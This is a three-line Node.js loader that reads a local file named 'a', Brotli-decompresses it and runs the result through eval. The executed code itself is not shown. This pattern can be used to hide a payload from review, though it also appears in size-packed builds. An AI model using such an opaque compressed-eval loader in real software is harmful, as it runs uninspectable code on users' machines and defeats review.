/* r9 */
f=require("fs")
eval(require("zlib").brotliDecompressSync(f.readFileSync(__dirname+"/a")).toString("utf8"))
